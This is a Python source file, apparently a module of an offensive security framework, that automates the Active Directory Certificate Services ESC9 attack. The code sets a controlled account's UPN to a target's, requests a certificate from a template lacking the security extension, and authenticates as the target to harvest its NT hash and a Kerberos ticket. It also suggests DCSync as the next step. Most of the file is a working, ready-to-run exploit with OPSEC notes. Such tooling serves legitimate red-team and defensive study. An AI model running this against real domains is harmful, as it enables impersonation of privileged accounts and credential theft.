"""
winxploit.modules.ad.adcs.esc9 - ESC9: CT_FLAG_NO_SECURITY_EXTENSION
======================================================================

Exploits **ESC9** -- a misconfiguration where the certificate template
has the ``CT_FLAG_NO_SECURITY_EXTENSION`` (``0x00080000``) flag set in
``msPKI-Enrollment-Flag``.  When this flag is set, the CA does not
embed the ``szOID_NTDS_CA_SECURITY_EXT`` (OID 1.3.6.1.4.1.311.25.2)
security extension in issued certificates.

This security extension normally maps the certificate to a specific AD
object (via the SID).  Without it, the certificate-to-account mapping
relies on weaker mechanisms (UPN or DNS name), enabling impersonation.

**Vulnerability conditions**:

1. Template has ``CT_FLAG_NO_SECURITY_EXTENSION`` set.
2. Template has a client authentication EKU.
3. The attacker has enrollment permissions.
4. The ``StrongCertificateBindingEnforcement`` registry value on DCs is
   not set to ``2`` (full enforcement).

**Attack flow**:

1. The attacker controls Account A (e.g., via GenericWrite on Account A).
2. Set Account A's UPN to the target user's UPN (e.g., administrator).
3. Request a certificate for Account A using the vulnerable template.
4. Restore Account A's UPN.
5. Authenticate with the certificate -- the DC maps it to the target
   user because the security extension is absent.

**OPSEC Considerations**:

- Modifying the UPN attribute generates AD change events.
- Certificate enrollment event on the CA.
- OPSEC rating: MEDIUM.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import contextlib
import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)


class ESC9Module(BaseModule):
    """Exploit ESC9: abuse CT_FLAG_NO_SECURITY_EXTENSION to impersonate
    users via weak certificate mapping.

    Typical usage::

        use ad/adcs/esc9
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set TEMPLATE_NAME VulnTemplate
        set CONTROLLED_ACCOUNT svc_account
        set TARGET_USER administrator
        run
    """

    name = "ad/adcs/esc9"
    description = (
        "ESC9 -- abuse CT_FLAG_NO_SECURITY_EXTENSION flag for "
        "certificate impersonation via weak mapping"
    )
    authors = [
        "Oliver Lyak (Certipy research)",
        "Hackchive Labs",
    ]
    references = [
        "https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-attack-paths-01a03c2b76e7",
        "https://github.com/ly4k/Certipy",
        "https://attack.mitre.org/techniques/T1649/",
    ]
    mitre_attack = ["T1649"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "UPN modification on controlled account (Event ID 4738)",
        "Certificate enrollment event (Event ID 4887)",
        "PKINIT authentication events",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Template with CT_FLAG_NO_SECURITY_EXTENSION",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="CONTROLLED_ACCOUNT",
            description="Account the attacker can modify (GenericWrite)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description="Target user to impersonate (sAMAccountName)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="LDAP_SCHEME",
            description="LDAP scheme",
            option_type=OptionType.ENUM,
            required=True,
            default="ldaps",
            choices=["ldap", "ldaps"],
        )

    async def check(self, session: Any) -> CheckResult:
        """Check for ESC9 vulnerable template."""
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
                scheme=self.get_option("LDAP_SCHEME"),
            )

            template_name = self.get_option("TEMPLATE_NAME")
            for tpl in find_result.vulnerable_templates:
                if tpl.template_name.lower() == template_name.lower():
                    if any("ESC9" in v.upper() for v in tpl.vulnerabilities):
                        return CheckResult.likely_vulnerable(
                            confidence=0.90,
                            details=(
                                f"Template '{template_name}' has "
                                f"CT_FLAG_NO_SECURITY_EXTENSION (ESC9)"
                            ),
                        )
                    if tpl.no_security_extension:
                        return CheckResult.likely_vulnerable(
                            confidence=0.80,
                            details=(
                                f"Template '{template_name}' has "
                                f"no_security_extension flag set"
                            ),
                        )

            return CheckResult.not_vulnerable(
                details=f"Template '{template_name}' is not vulnerable to ESC9",
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False, confidence=0.0, details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Exploit ESC9: modify UPN, request cert, authenticate."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        template_name = self.get_option("TEMPLATE_NAME")
        controlled = self.get_option("CONTROLLED_ACCOUNT")
        target_user = self.get_option("TARGET_USER")
        domain = self.get_option("DOMAIN")
        rhost = self.get_option("RHOST")
        scheme = self.get_option("LDAP_SCHEME")

        output_lines.append("=" * 72)
        output_lines.append("  ESC9 -- No Security Extension Exploitation")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:          {rhost}")
        output_lines.append(f"  Domain:             {domain}")
        output_lines.append(f"  Controlled account: {controlled}")
        output_lines.append(f"  Target user:        {target_user}")
        output_lines.append(f"  Template:           {template_name}")
        output_lines.append("")

        wrapper = self._build_wrapper()
        upn_modified = False

        try:
            # Step 1: Modify controlled account UPN
            output_lines.append(
                f"[*] Step 1: Setting {controlled}'s UPN to {target_user} ..."
            )
            target_upn = f"{target_user}@{domain}"
            upn_ok = await self._set_upn(session, controlled, target_upn, domain, rhost)
            if upn_ok:
                output_lines.append(f"[+] UPN set to {target_upn}")
                upn_modified = True
            else:
                return ModuleResult.failure(
                    error=f"Failed to set UPN on {controlled}",
                    output="\n".join(output_lines),
                )
            output_lines.append("")

            # Step 2: Request certificate
            output_lines.append("[*] Step 2: Requesting certificate ...")
            req_result = await wrapper.req(
                session,
                ca=ca_name,
                template=template_name,
                scheme=scheme,
            )

            if req_result.success and req_result.pfx_path:
                output_lines.append(f"[+] Certificate obtained: {req_result.pfx_path}")
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=req_result.pfx_path,
                    action=ArtifactAction.CREATED,
                    description=f"ESC9 certificate (maps to {target_user})",
                ))
            else:
                return ModuleResult.failure(
                    error="Certificate request failed",
                    output="\n".join(output_lines),
                )
            output_lines.append("")

            # Step 3: Restore original UPN
            output_lines.append("[*] Step 3: Restoring original UPN ...")
            original_upn = f"{controlled}@{domain}"
            restore_ok = await self._set_upn(session, controlled, original_upn, domain, rhost)
            if restore_ok:
                output_lines.append(f"[+] UPN restored to {original_upn}")
                upn_modified = False
            else:
                output_lines.append("[!] WARNING: Failed to restore UPN!")
            output_lines.append("")

            # Step 4: Authenticate -- DC maps cert to target via weak mapping
            output_lines.append("[*] Step 4: Authenticating (weak mapping) ...")
            auth_result = await wrapper.auth(
                session,
                pfx=req_result.pfx_path,
                username=target_user,
                domain=domain,
                dc_ip=rhost,
            )

            if auth_result.success and auth_result.nt_hash:
                output_lines.append("[+] Authentication successful!")
                output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                credentials.append(CredentialInfo(
                    cred_type="ntlm_hash",
                    domain=domain,
                    username=target_user,
                    value=auth_result.nt_hash,
                    source=f"ESC9 weak mapping via '{template_name}'",
                ))
                if auth_result.ccache_path:
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=auth_result.ccache_path,
                        action=ArtifactAction.CREATED,
                        description=f"TGT for {target_user}",
                    ))
            else:
                output_lines.append("[-] Authentication failed")
                output_lines.append(
                    "[*]   StrongCertificateBindingEnforcement may be set to 2"
                )

            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC9 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(
                f"  UPN restored:   {'Yes' if not upn_modified else 'NO'}"
            )
            output_lines.append(
                f"  Certificate:    {'Obtained' if req_result.success else 'Failed'}"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            if upn_modified:
                original_upn = f"{controlled}@{domain}"
                with contextlib.suppress(Exception):
                    await self._set_upn(session, controlled, original_upn, domain, rhost)
            return ModuleResult.failure(
                error=f"ESC9 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC9",
                "controlled_account": controlled,
                "target_user": target_user,
                "template_name": template_name,
                "certificate_obtained": req_result.success,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649"],
            next_recommended=["credential/kerberos/dcsync"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Restore the controlled account's original UPN."""
        controlled = self.get_option("CONTROLLED_ACCOUNT")
        domain = self.get_option("DOMAIN")
        rhost = self.get_option("RHOST")
        original_upn = f"{controlled}@{domain}"
        return await self._set_upn(session, controlled, original_upn, domain, rhost)

    async def _set_upn(
        self, session: Any, account: str, upn: str, domain: str, dc: str,
    ) -> bool:
        """Set the userPrincipalName attribute on an account."""
        # Sanitize all user-controlled inputs to prevent command injection
        s_dc = sanitize_command_arg(dc)
        s_domain = sanitize_command_arg(domain)
        s_username = sanitize_command_arg(self.get_option("USERNAME"))
        s_password = sanitize_command_arg(self.get_option("PASSWORD") or "")
        s_account = sanitize_command_arg(account)
        s_upn = sanitize_command_arg(upn)

        base_dn = ",".join(f"DC={p}" for p in s_domain.split("."))
        cmd = (
            f"python3 -c \""
            f"import ldap3; "
            f"s = ldap3.Server('{s_dc}', get_info=ldap3.ALL); "
            f"c = ldap3.Connection(s, user='{s_domain}\\\\{s_username}', "
            f"password='{s_password}', auto_bind=True); "
            f"c.search('{base_dn}', '(sAMAccountName={s_account})', "
            f"attributes=['distinguishedName']); "
            f"dn = str(c.entries[0].entry_dn) if c.entries else ''; "
            f"print(dn); "
            f"c.modify(dn, {{'userPrincipalName': [(ldap3.MODIFY_REPLACE, ['{s_upn}'])]}}) "
            f"if dn else None; "
            f"print('OK' if c.result['result'] == 0 else 'FAIL')"
            f"\""
        )
        try:
            result = await session.execute(cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            return "OK" in stdout
        except Exception as exc:
            logger.error("Failed to set UPN on %s: %s", account, exc)
            return False

    def _build_wrapper(self) -> CertipyWrapper:
        return CertipyWrapper(
            target=self.get_option("RHOST"),
            domain=self.get_option("DOMAIN"),
            username=self.get_option("USERNAME"),
            password=self.get_option("PASSWORD"),
            ntlm_hash=self.get_option("NTLM_HASH"),
        )
